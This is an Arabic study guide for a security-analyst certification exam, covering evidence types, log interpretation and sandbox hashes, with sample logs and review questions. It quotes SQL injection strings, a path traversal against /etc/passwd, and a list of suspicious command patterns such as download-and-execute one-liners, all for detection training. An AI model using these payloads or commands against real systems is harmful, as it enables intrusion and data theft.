### 3.4.b — الدليل المعزز (Corroborative evidence)

#### الشرح

**الدليل المعزز (Corroborative evidence)** دليل إضافي **يدعم ويؤكد** دليلاً أو ادعاءً موجوداً، ويأتي غالباً **من مصدر مستقل**. هو لا يثبت الواقعة وحده بالضرورة، لكنه يرفع الثقة في الاستنتاج ويضعف احتمال أن يكون الدليل الأول خطأً أو مزوراً. فكرة التحقيق الأمني كلها قائمة على **التعزيز المتبادل**: لا يُبنى قرار مهم (مثل فصل موظف أو الإعلان عن تسريب بيانات) على سجل واحد.

**لماذا نحتاجه في الأمن الرقمي تحديداً؟**

- **السجلات قابلة للخطأ:** ساعة غير متزامنة، أو تطبيع خاطئ في الـ SIEM، أو عنوان مترجم بالـ NAT.
- **السجلات قابلة للتلاعب:** مهاجم بصلاحيات مسؤول يستطيع حذف أو تعديل سجلات الجهاز المخترق، لكن يصعب عليه تعديل سجلات الـ Firewall والـ Proxy والـ DNS في الوقت نفسه.
- **السجل الواحد يروي جزءاً:** الـ EDR يرى العملية، والـ Firewall يرى الاتصال، والـ Proxy يرى الـ URL، والـ DNS يرى النطاق. اجتماعها يعطي القصة كاملة.

**أمثلة:**

| الدليل الأساسي | الدليل المعزز (مصدر مستقل) |
|---|---|
| حدث 4624 بتسجيل دخول الحساب `j.smith` إلى Server الساعة 02:13 | سجل الـ VPN يُظهر اتصال `j.smith` من عنوان خارجي في 02:11 |
| تنبيه IDS عن تنزيل ملف تنفيذي | الـ EDR يسجل إنشاء الملف وتشغيله على الجهاز نفسه بعد ثوانٍ |
| الـ EDR يُظهر اتصال عملية بـ `198.51.100.23:443` | سجل الـ Firewall يُظهر الـ Session بالحجم والمدة، وNetFlow يؤكدها |
| موظف يدعي أنه لم يكن في المكتب | سجل الكاميرا وسجل بطاقة الدخول |

**الاستقلالية هي الأساس:** سجلان من النظام نفسه (مثلاً حدثان من الجهاز المخترق نفسه) أضعف تعزيزاً من سجلين من نظامين مستقلين. كذلك تقرير الـ SIEM الذي يجمع سجل الـ Firewall ليس تعزيزاً مستقلاً لسجل الـ Firewall؛ هو النسخة نفسها.

```mermaid
flowchart LR
    EDR["EDR: rt.exe اتصل بـ 198.51.100.23"] --> CLAIM(("الاستنتاج:\nجهاز FIN-PC-015 يتواصل مع C2"))
    FW["Firewall: جلسة 10.10.20.15 → 198.51.100.23:443"] --> CLAIM
    DNS["DNS: استعلام cdn-update.example.net → 198.51.100.23"] --> CLAIM
    NF["NetFlow: 412 جلسة صغيرة منتظمة"] --> CLAIM
```

#### مثال عملي

تنبيه أولي من الـ EDR يقول إن `FIN-PC-015` شغّل `rt.exe` الذي اتصل بعنوان خارجي. يبحث المحلل عن تعزيز:

```text
# Firewall (ASA-style syslog, representative)
Mar 14 2026 09:43:12: %ASA-6-302013: Built outbound TCP connection 88123 for outside:198.51.100.23/443 (198.51.100.23/443) to inside:10.10.20.15/50213 (203.0.113.10/50213)
Mar 14 2026 09:44:02: %ASA-6-302014: Teardown TCP connection 88123 for outside:198.51.100.23/443 to inside:10.10.20.15/50213 duration 0:00:50 bytes 4877 TCP FINs

# DNS resolver log (representative)
14-Mar-2026 09:43:11.902 client 10.10.20.15#53002: query: cdn-update.example.net IN A + (10.10.0.53)
```

ثلاثة مصادر مستقلة (Endpoint، Firewall، DNS) تؤكد الاتصال في الثانية نفسها تقريباً. الآن صار الاستنتاج قوياً، حتى لو حذف المهاجم لاحقاً سجلات الجهاز.

#### الأخطاء الشائعة

- **اعتبار نسختين من السجل نفسه تعزيزاً:** التعزيز يحتاج مصدراً مستقلاً.
- **مقارنة أوقات دون مراعاة المناطق الزمنية وانحراف الساعات** فيبدو التعزيز متناقضاً.
- **إهمال الـ NAT:** العنوان في سجل الـ Firewall الخارجي يختلف عن عنوان الجهاز الداخلي.
- **الاكتفاء بدليل واحد في قرار حرج** لأنه «واضح».
- **الخلط بين المعزز وغير المباشر:** المعزز يدعم دليلاً آخر، وغير المباشر يحتاج استنتاجاً.

#### استكشاف الأعطال

1. **لا تجد التعزيز في الـ Firewall:** تحقق من أن مستوى التسجيل يشمل بناء الاتصالات (رسائل المستوى 6 في ASA مثلاً)، وأن الاتصال لم يمر بمسار آخر (Proxy أو VPN Tunnel).
2. **فرق دقائق بين المصادر:** راجع إعدادات NTP في كل جهاز وسجل الانحراف في التقرير.
3. **مصدر يناقض الآخر:** لا تتجاهل التناقض؛ قد يكشف تلاعباً بالسجلات أو خطأً في الاستنتاج الأول.
4. **عنوان خارجي مترجم:** استخدم سجلات الـ NAT (NAT/PAT) لربطه بالجهاز الداخلي.

#### نقاط مهمة للامتحان

- الدليل المعزز يدعم دليلاً موجوداً ويؤكده، ويُفضل أن يكون من مصدر مستقل.
- يرفع الثقة ويحمي من الخطأ والتلاعب بالسجلات.
- أمثلة: سجل Firewall يؤكد اتصالاً رآه الـ EDR؛ سجل VPN يؤكد تسجيل دخول.
- في السؤال ابحث عن «يؤكد» (Confirms) أو «يدعم» (Supports).
- مزامنة الوقت (NTP) شرط لربط الأدلة المعززة.

#### أسئلة مراجعة

1. الـ IDS نبّه على تنزيل ملف ضار، ثم وجد المحلل الملف على القرص في الوقت نفسه. ما نوع دليل القرص بالنسبة لتنبيه الـ IDS؟
   <details><summary>الإجابة</summary>معزز، لأنه يؤكد تنبيه الـ IDS من مصدر مستقل.</details>
2. لماذا تُعد سجلات الجهاز المخترق وحدها ضعيفة؟
   <details><summary>الإجابة</summary>لأن المهاجم بصلاحيات عالية قد يعدلها أو يحذفها، فتحتاج تعزيزاً من مصادر خارجه كالـ Firewall والـ DNS.</details>
3. هل تقرير SIEM يعرض سجل Firewall تعزيزٌ مستقل لسجل الـ Firewall نفسه؟
   <details><summary>الإجابة</summary>لا، هو النسخة نفسها من المصدر نفسه؛ التعزيز يحتاج مصدراً مستقلاً.</details>
4. ما الشرط التقني لربط أدلة من مصادر متعددة زمنياً؟
   <details><summary>الإجابة</summary>تزامن الساعات (NTP) وتوحيد المناطق الزمنية (يفضل UTC).</details>
5. أعط مثالاً لدليل معزز لتسجيل دخول مشبوه عبر RDP.
   <details><summary>الإجابة</summary>سجل الـ Firewall أو NetFlow يُظهر Session TCP 3389 من العنوان نفسه في الوقت نفسه، أو سجل الـ VPN يُظهر المستخدم متصلاً.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- [Lab: Interpreting OS, SIEM, SOAR, application and command-line logs, and classifying best, corroborative and indirect evidence](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-03-log-interpretation-evidence-types/README.md) — المستوى الأساسي.
- [Lab: Attribution and chain of custody: assets, threat actors, indicators of compromise vs attack, evidence intake and integrity](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-04-attribution-chain-of-custody/README.md) — المستوى الأساسي.
- [Lab: Endpoint persistence investigation on Linux and Windows: systemd, cron, profiles, SSH keys, ld.so.preload, SUID, Run keys, tasks, services and WMI](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-07-endpoint-persistence-investigation/README.md) — المستوى المتوسط.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.4.b.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.4.c"></a>
### 3.4.c — الدليل غير المباشر (Indirect evidence)

#### الشرح

**الدليل غير المباشر (Indirect evidence)**، ويُسمى أيضاً **الظرفي (Circumstantial)**، هو دليل لا يثبت الواقعة بنفسه، بل يتطلب **استنتاجاً** أو سلسلة استنتاجات للوصول إليها. يقابله **الدليل المباشر (Direct evidence)** الذي يثبت الواقعة دون استنتاج (مثل تسجيل فيديو يظهر الفعل، أو سجل يوثق تنفيذ الأمر من الحساب نفسه).

**أمثلة في سياق SOC:**

- الحساب `j.smith` كان مسجلاً على الجهاز وقت تشغيل الأداة الضارة ← لا يثبت أنه شغّلها (ربما سُرق الحساب أو شُغلت آلياً)، لكنه يسمح بالاستنتاج.
- اتصال VPN من بلد لم يزره الموظف أبداً ← يوحي بسرقة الحساب ولا يثبتها.
- ارتفاع مفاجئ في حجم الحركة الصادرة من Server قاعدة البيانات ليلاً ← يوحي بتسريب، ولا يثبت ما الذي خرج.
- وجود أدوات اختراق في مجلد مستخدم ← يوحي بالنية، ولا يثبت استخدامها ضد هدف بعينه.
- تطابق المنطقة الزمنية لساعات نشاط المهاجم مع منطقة جغرافية ← ظرفي في الإسناد.

**هل الدليل غير المباشر ضعيف؟** ليس بالضرورة. **مجموعة** أدلة ظرفية متسقة قد تكون مقنعة جداً، بشرط ألا يوجد تفسير بديل معقول. لكن كل دليل منها وحده قابل لتفسيرات متعددة، ولذلك:

- يُقوى بأدلة معززة من مصادر مستقلة.
- يُبحث عن أدلة **تنفي** الاستنتاج أيضاً (تفسير بديل)، لا عن الأدلة المؤيدة فقط (تجنب الانحياز التأكيدي Confirmation bias).
- يُذكر في التقرير بصيغة احتمالية: «يشير إلى» و«يتسق مع».

| السؤال | الدليل المباشر | الدليل غير المباشر |
|---|---|---|
| هل نُفذ الأمر؟ | سجل تدقيق يُظهر الأمر وسطره والحساب | ملف ناتج عن الأمر وُجد لاحقاً |
| من نفذه؟ | Session موثقة بالبصمة والـ MFA وتسجيل الشاشة | الحساب كان مسجلاً على الجهاز |
| هل خرجت البيانات؟ | PCAP يحتوي محتوى الملف | NetFlow يُظهر حجماً كبيراً صادراً |

```mermaid
flowchart LR
    A["الحساب مسجل وقت الحدث"] --> I{"استنتاج"}
    B["VPN من بلد غير معتاد"] --> I
    C["MFA رُفض مرتين قبلها"] --> I
    I --> H["فرضية: الحساب مسروق وليس الموظف هو الفاعل"]
    H --> V["ابحث عن تعزيز وعن تفسير بديل"]
```

#### مثال عملي

ملاحظات تحقيق في تسريب محتمل (NetFlow ممثل بصيغة مختصرة؛ مخرجات تمثيلية):

```text
Date flow start          Duration  Proto  Src IP:Port            Dst IP:Port          Packets   Bytes
2026-03-15 02:14:09.331  1802.410  TCP    10.10.50.10:51544  ->  203.0.113.140:443    1.9 M     2.6 G
```

ما يثبته هذا السجل **مباشرة**: جهاز قاعدة البيانات `10.10.50.10` أرسل نحو 2.6 GB إلى عنوان خارجي خلال 30 دقيقة ليلاً. ما لا يثبته: **محتوى** البيانات (ربما Backup مشروع إلى مزود سحابي). إذن هو دليل **غير مباشر** على تسريب قاعدة الزبائن. يحتاج المحلل: هل `203.0.113.140` تابع لمزود الـ Backup الرسمي؟ هل جدول النسخ يعمل في هذا الوقت؟ هل الـ EDR يُظهر أداة ضغط وتشفير غير معتادة؟ إن كانت الإجابات «لا، لا، نعم» يتقوى الاستنتاج.

#### الأخطاء الشائعة

- **التعامل مع الدليل الظرفي كدليل قاطع** وإصدار حكم على موظف.
- **الانحياز التأكيدي:** جمع ما يؤيد الفرضية وتجاهل ما ينفيها.
- **الخلط في الامتحان:** إذا كان الدليل يحتاج «استنتاجاً» فهو غير مباشر؛ إن كان «الأصل» فهو أفضل؛ إن كان «يؤكد دليلاً آخر» فهو معزز.
- **صياغة التقرير بلغة اليقين** بدلاً من «يتسق مع».
- **إهمال التفسيرات المشروعة** مثل الـ Backup والتحديثات.

#### استكشاف الأعطال

1. **فرضيتان تفسران الأدلة نفسها:** ابحث عن دليل يفرق بينهما (مثلاً جدول عمل الـ Backup أو عملية الإرسال على الـ Server).
2. **الدليل الظرفي الوحيد قديم:** قد يتعارض مع تغييرات لاحقة في الشبكة؛ تحقق من حالة الأصول في ذلك الوقت.
3. **إدارة تطلب حكماً قاطعاً:** قدّم الاستنتاج بدرجة ثقة واذكر الأدلة الناقصة وما يلزم لاستكمالها.
4. **دليل مباشر مفقود بسبب التشفير:** اعتمد على سجلات الـ Host (EDR) لتحويل الظرفي إلى مباشر.

#### نقاط مهمة للامتحان

- الدليل غير المباشر (الظرفي) يتطلب استنتاجاً لإثبات الواقعة.
- مثال كلاسيكي: NetFlow يُظهر حجماً كبيراً دون المحتوى؛ أو وجود الحساب على الجهاز وقت الحدث.
- مجموعة أدلة ظرفية متسقة قد تكون قوية، لكن كل واحد منها وحده قابل لتفسيرات.
- يقابله الدليل المباشر الذي لا يحتاج استنتاجاً.
- ميز بين الأنواع الثلاثة بالكلمات: أصل = أفضل؛ يؤكد = معزز؛ استنتاج = غير مباشر.

#### أسئلة مراجعة

1. سجل يُظهر أن الحساب `admin2` كان مسجلاً على الـ Server وقت حذف قاعدة البيانات. ما نوع الدليل بالنسبة لإثبات أن صاحب الحساب حذفها؟
   <details><summary>الإجابة</summary>غير مباشر (ظرفي)، لأنه يحتاج استنتاجاً؛ قد يكون الحساب مسروقاً أو الحذف آلياً.</details>
2. ما الفرق بين الدليل المباشر وغير المباشر؟
   <details><summary>الإجابة</summary>المباشر يثبت الواقعة دون استنتاج، وغير المباشر يتطلب استنتاجاً أو سلسلة استنتاجات للوصول إليها.</details>
3. لماذا NetFlow دليل غير مباشر على تسريب البيانات؟
   <details><summary>الإجابة</summary>لأنه يسجل البيانات الوصفية (العناوين والـ Ports والحجم والمدة) لا المحتوى، فلا يثبت ما الذي خرج.</details>
4. ما الانحياز التأكيدي ولماذا يرتبط بالأدلة الظرفية؟
   <details><summary>الإجابة</summary>ميل المحقق إلى البحث عما يؤيد فرضيته وتجاهل ما ينفيها؛ وخطره أكبر مع الأدلة الظرفية لأنها قابلة لتفسيرات متعددة.</details>
5. كيف تقوي استنتاجاً مبنياً على أدلة ظرفية؟
   <details><summary>الإجابة</summary>بإضافة أدلة معززة مستقلة، واستبعاد التفسيرات البديلة المشروعة، والحصول على دليل مباشر إن أمكن (مثل سجل EDR أو PCAP بالمحتوى).</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- [Lab: Interpreting OS, SIEM, SOAR, application and command-line logs, and classifying best, corroborative and indirect evidence](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-03-log-interpretation-evidence-types/README.md) — المستوى الأساسي.
- [Lab: Attribution and chain of custody: assets, threat actors, indicators of compromise vs attack, evidence intake and integrity](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-04-attribution-chain-of-custody/README.md) — المستوى الأساسي.
- [Lab: Endpoint persistence investigation on Linux and Windows: systemd, cron, profiles, SSH keys, ld.so.preload, SUID, Run keys, tasks, services and WMI](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-07-endpoint-persistence-investigation/README.md) — المستوى المتوسط.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.4.c.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.5"></a>
### 3.5 — تفسير سجلات نظام التشغيل والـ SIEM والـ SOAR والتطبيقات وسطر الأوامر (Interpret operating system, SIEM, SOAR platform, application, or command line logs to identify an event)

#### الشرح

هذا الهدف عملي بامتياز: سيعرض عليك الامتحان مقطع سجل، وعليك أن تقول **ماذا حدث**. لا يكفي حفظ أرقام الأحداث؛ يجب أن تعرف أين تبحث في كل سطر: **الوقت، والمصدر، والفاعل (الحساب أو العملية)، والفعل، والهدف، والنتيجة**.

**أولاً — سجلات Windows:** ثلاثة سجلات كلاسيكية: **Security** و**System** و**Application**، إضافة إلى سجلات التطبيقات والخدمات مثل `Microsoft-Windows-Sysmon/Operational` و`Microsoft-Windows-PowerShell/Operational`. أهم معرفات سجل الأمان:

| المعرف | المعنى | ما تبحث عنه |
|---|---|---|
| 4624 | تسجيل دخول ناجح | Logon Type: 2 تفاعلي، 3 شبكة، 5 خدمة، 7 فك قفل، 10 RDP؛ وعنوان المصدر |
| 4625 | فشل تسجيل الدخول | تكرار من عنوان واحد = تخمين؛ وعلى حسابات كثيرة = Password spraying |
| 4634 / 4647 | تسجيل خروج | مدة الـ Session |
| 4648 | تسجيل دخول ببيانات اعتماد صريحة | `runas` أو حركة جانبية |
| 4672 | منح امتيازات خاصة | دخول حساب إداري |
| 4688 | إنشاء عملية | مع نص الأمر الكامل إذا فُعل |
| 4720 / 4732 / 4728 | إنشاء حساب / إضافة إلى مجموعة محلية / عامة | بقاء ورفع صلاحيات |
| 4740 | قفل حساب | نتيجة تخمين |
| 1102 | مسح سجل الأمان | تهرب دفاعي، خطير دائماً |
| 7045 (System) | تثبيت خدمة | تنفيذ عن بعد وبقاء |
| 4104 (PowerShell) | تسجيل كتل الـ Script | محتوى الـ Script بعد فك الترميز |

ومن **Sysmon**: 1 إنشاء عملية مع الـ Hash والأب، 3 اتصال شبكي، 7 تحميل صورة/DLL، 8 CreateRemoteThread، 10 الوصول إلى عملية، 11 إنشاء ملف، 12–14 الـ Registry، 22 استعلام DNS.

**ثانياً — سجلات Linux:** Syslog بصيغة `<الوقت> <المضيف> <البرنامج>[PID]: <الرسالة>`، وفيها مستوى الخطورة (Severity 0 طارئ حتى 7 تصحيح) والمرفق (Facility مثل auth وkern). أهم الملفات: `/var/log/auth.log` أو `/var/log/secure`، و`/var/log/syslog` أو `/var/log/messages`، وسجلات `auditd` في `/var/log/audit/audit.log`، و`journalctl` لـ systemd، و`~/.bash_history` لأوامر المستخدم.

**ثالثاً — سجلات التطبيقات:** أشهرها سجل الوصول للـ Web server بصيغة Combined Log Format: العنوان، والهوية، والوقت، والـ Request، ورمز الحالة، والحجم، والـ Referer، والـ User-Agent. رموز الحالة مهمة: 200 نجح، 301/302 تحويل، 401/403 رفض، 404 غير موجود (كثرتها = استطلاع)، 500 خطأ في الـ Server (قد يعني محاولة حقن).

**رابعاً — الـ SIEM:** نظام **إدارة المعلومات والأحداث الأمنية (SIEM)** يجمع السجلات من كل المصادر، و**يطبّعها (Normalization)** في حقول موحدة، و**يربطها (Correlation)** بقواعد عبر المصادر، ويعرض تنبيهات بأولوية. فتفسير تنبيه SIEM يعني فهم **القاعدة** التي أطلقته والأحداث الخام التي تحتها.

**خامساً — الـ SOAR:** منصة **التنسيق والأتمتة والاستجابة الأمنية (SOAR)** تنفذ **أدلة تشغيل (Playbooks)** آلية: إثراء التنبيه (سمعة العنوان، Hash في خدمات الاستخبارات)، ثم فتح تذكرة، ثم إجراء (عزل جهاز، حظر عنوان، تعطيل حساب) بموافقة بشرية أو دونها. سجل الـ SOAR يروي ما فعلته الأتمتة وبأي نتيجة، وهو جزء من الأدلة.

**سادساً — الـ CLI:** سجلات PowerShell (4103/4104)، وتاريخ Bash، و`auditd` بقواعد `execve`. علامات الخطر: `-EncodedCommand`، و`IEX`/`Invoke-Expression`، و`DownloadString`، و`certutil -urlcache`، و`curl ... | sh`، و`base64 -d`، و`chmod +x` في `/tmp`.

```mermaid
flowchart LR
    SRC["مصادر: Windows، Linux، Firewall، Proxy، EDR، تطبيقات"] --> SIEM["SIEM: جمع → تطبيع → ربط → تنبيه"]
    SIEM --> SOAR["SOAR Playbook: إثراء → تذكرة → قرار → إجراء"]
    SOAR --> ACT["عزل / حظر / تعطيل حساب"]
    SOAR --> AN["محلل: مراجعة وتصعيد"]
```

#### مثال عملي

**أ) تخمين كلمات مرور ثم نجاح (Linux، مخرجات تمثيلية):**

```text
Mar 14 02:11:51 bastion sshd[3120]: Failed password for invalid user oracle from 203.0.113.77 port 40112 ssh2
Mar 14 02:11:53 bastion sshd[3122]: Failed password for root from 203.0.113.77 port 40118 ssh2
Mar 14 02:12:40 bastion sshd[3190]: Accepted password for deploy from 203.0.113.77 port 40366 ssh2
Mar 14 02:12:41 bastion sshd[3190]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)
Mar 14 02:13:05 bastion sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash
```

الحدث: تخمين من `203.0.113.77` (حسابات غير موجودة ثم root)، ثم **نجاح** لحساب `deploy`، ثم رفع صلاحية إلى root عبر `sudo`. هذا اختراق مؤكد وليس مجرد محاولة.

**ب) Windows (حدث 4625 ثم 4624 بنوع 10 — مقتطف تمثيلي):**

```text
EventID=4625 Account Name: helpdesk  Failure Reason: Unknown user name or bad password.  Logon Type: 10  Source Network Address: 203.0.113.77
EventID=4624 Account Name: helpdesk  Logon Type: 10  Source Network Address: 203.0.113.77  Logon ID: 0x3E7A1F
EventID=4720 A user account was created. Subject: helpdesk  New Account: svc_backup2
EventID=4732 A member was added to a security-enabled local group. Member: svc_backup2  Group: Administrators
```

الحدث: دخول RDP (النوع 10) بعد فشل، ثم إنشاء حساب جديد وإضافته إلى المسؤولين = بقاء.

**ج) سجل Web server (Combined Log Format):**

```text
198.51.100.9 - - [14/Mar/2026:10:20:01 +0000] "GET /products.php?id=1%27%20OR%20%271%27=%271 HTTP/1.1" 500 312 "-" "sqlmap/1.8"
198.51.100.9 - - [14/Mar/2026:10:20:03 +0000] "GET /products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 200 5120 "-" "sqlmap/1.8"
```

بعد فك ترميز الـ URL: `id=1' OR '1'='1` ثم `UNION SELECT` — محاولة **حقن SQL** بأداة آلية، والرمز 200 مع حجم أكبر يوحي بنجاح استخراج البيانات.

**د) سجل SOAR (تمثيلي):**

```text
2026-03-14T10:21:10Z playbook=web-sqli-response step=enrich ip=198.51.100.9 reputation=malicious
2026-03-14T10:21:12Z playbook=web-sqli-response step=block action=add_to_blocklist device=edge-fw result=success
2026-03-14T10:21:15Z playbook=web-sqli-response step=ticket id=INC-20260314-0042 severity=high assignee=tier2
```

#### الأخطاء الشائعة

- **قراءة 4625 وحده كاختراق:** الفشل محاولة؛ الاختراق هو النجاح (4624) بعدها.
- **تجاهل نوع تسجيل الدخول** في 4624: النوع 3 (شبكة) طبيعي جداً، والنوع 10 من الإنترنت ليس طبيعياً.
- **عدم فك ترميز URL** فيفوت الحقن والـ Path traversal (`%2e%2e%2f` = `../`).
- **إغفال الحدث 1102:** مسح سجل الأمان علامة قوية على مهاجم يخفي أثره.
- **الثقة بتنبيه SIEM دون فتح الأحداث الخام** التي أطلقته.

#### استكشاف الأعطال

1. **لا ترى نص الأمر الكامل في 4688:** فعّل «Include command line in process creation events» عبر Group Policy أو انشر Sysmon.
2. **أوقات السجلات متضاربة:** تحقق من NTP ومن المنطقة الزمنية لكل مصدر (Syslog التقليدي بلا سنة ولا منطقة).
3. **الـ SIEM لا يطابق قاعدة:** تحقق من تحليل الحقول (Parsing) لذلك المصدر؛ حقل باسم مختلف يكسر القاعدة.
4. **Playbook في الـ SOAR فشل:** راجع سجل الخطوات لمعرفة الخطوة الفاشلة (صلاحيات API، انتهاء صلاحية مفتاح، جهاز لا يستجيب).

#### نقاط مهمة للامتحان

- احفظ: 4624 نجاح، 4625 فشل، 4688 عملية، 4720 حساب جديد، 4732 إضافة لمجموعة محلية، 1102 مسح السجل، 7045 خدمة جديدة.
- أنواع الدخول المهمة: 2 تفاعلي، 3 شبكة، 10 RDP.
- Linux: auth.log/secure لتسجيل الدخول وsudo؛ وصيغة Syslog تتضمن Facility وSeverity (0–7).
- الـ SIEM يجمع ويطبع ويربط؛ والـ SOAR يؤتمت الإثراء والاستجابة بأدلة التشغيل.
- في سجلات الويب: رموز الحالة والـ User-Agent وفك ترميز الـ URL تكشف الهجوم.

#### أسئلة مراجعة

1. خمسون حدث 4625 على خمسين حساباً مختلفاً من عنوان واحد خلال دقيقتين. ما الهجوم؟
   <details><summary>الإجابة</summary>رش كلمات المرور (Password spraying): كلمة مرور شائعة تُجرب على حسابات كثيرة لتفادي قفل الحساب.</details>
2. ماذا يعني Logon Type 10 في الحدث 4624؟
   <details><summary>الإجابة</summary>تسجيل دخول تفاعلي عن بعد عبر Remote Desktop (RDP).</details>
3. ما الفرق بين وظيفة الـ SIEM ووظيفة الـ SOAR؟
   <details><summary>الإجابة</summary>الـ SIEM يجمع السجلات ويطبعها ويربطها ويولد التنبيهات؛ الـ SOAR ينسق ويؤتمت الاستجابة عبر Playbooks (إثراء، تذاكر، إجراءات).</details>
4. سطر في سجل الويب يحوي `GET /download.php?file=..%2f..%2f..%2fetc%2fpasswd`. ما الهجوم؟
   <details><summary>الإجابة</summary>اجتياز المسار (Directory/Path traversal) لقراءة `/etc/passwd`؛ `%2f` تعني `/`.</details>
5. لماذا يُعد الحدث 1102 مهماً دائماً؟
   <details><summary>الإجابة</summary>لأنه يعني مسح سجل الأمان، وهو فعل نادر في التشغيل الطبيعي وشائع لدى المهاجمين لإخفاء آثارهم.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [3.5 تفسير سجلات النظام](../ccst-cybersecurity-100-160/03-endpoint-security.md#topic-3.5) و[5.1 الـ SIEM والـ SOAR](../ccst-cybersecurity-100-160/05-incident-handling.md#topic-5.1) في كتاب CCST.
- [Lab: Operating system components for analysts: Windows and Linux processes, services, registry, scheduled tasks, cron, users, sockets and /proc](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-02-os-components-windows-linux/README.md) — المستوى الأساسي.
- [Lab: Interpreting OS, SIEM, SOAR, application and command-line logs, and classifying best, corroborative and indirect evidence](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-03-log-interpretation-evidence-types/README.md) — المستوى الأساسي.
- [Lab: Troubleshooting endpoint protection: host firewall rule order and policy, AV signature and exclusion faults, YARA rule tuning and FIM scope](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-06-hids-av-hostfw-tuning/README.md) — المستوى المتوسط.
- [Lab: Endpoint persistence investigation on Linux and Windows: systemd, cron, profiles, SSH keys, ld.so.preload, SUID, Run keys, tasks, services and WMI](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-07-endpoint-persistence-investigation/README.md) — المستوى المتوسط.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- [Lab: Endpoint defense in depth: purple-team replay against firewall, ASR, antimalware, application control, HIDS and log forwarding](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-11-endpoint-defense-in-depth/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.5.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.7.a"></a>
### 3.7.a — تقرير الـ Sandbox: القيم المجزأة (Hashes)

#### الشرح

هذا الموضوع والموضوعان التاليان تحت الهدف 3.6 «فسّر تقرير مخرجات أدوات تحليل البرامج الضارة مثل غرفة التفجير (Detonation chamber) أو الـ Sandbox». (يرقم المخطط الرسمي البنود 3.7.a–3.7.c رغم أنها تتبع الهدف 3.6، وتُحفظ الأرقام كما نُشرت.) **الـ Sandbox** بيئة معزولة مُراقبة (عادة VM) يُشغَّل فيها الملف المشبوه ليُسجل سلوكه دون خطر على الشبكة الحقيقية. أمثلتها: **Cisco Secure Malware Analytics** (المعروف سابقاً بـ Threat Grid)، وأدوات مفتوحة المصدر مثل CAPE (المشتقة من Cuckoo)، وخدمات أخرى. وتقرير الـ Sandbox يحوي عادة: بيانات الملف (Hashes)، والدرجة والحكم، والمؤشرات السلوكية، والعمليات، والملفات والـ Registry، والشبكة (DNS، HTTP، عناوين، URLs)، وصور الشاشة، وملف PCAP.

**القيمة المجزأة (Hash)** بصمة ثابتة الطول تُحسب من محتوى الملف بدالة تجزئة أحادية الاتجاه. أي تغيير ولو بت واحد يغيرها كلياً (تأثير الانهيار الجليدي Avalanche effect). في التقرير ستجد عادة:

| الـ Hash | الطول (Hex) | ملاحظة |
|---|---|---|
| MD5 | 32 حرفاً (128 بت) | مكسور تصادمياً؛ يُستخدم للتعريف السريع لا للأمان |
| SHA-1 | 40 حرفاً (160 بت) | مكسور تصادمياً أيضاً؛ ما زال يظهر في التقارير |
| SHA-256 | 64 حرفاً (256 بت) | المعيار الحالي للتعريف والمشاركة |
| SSDEEP | متغير | **تجزئة تقريبية (Fuzzy hash)**: تقيس التشابه بين ملفات متقاربة |
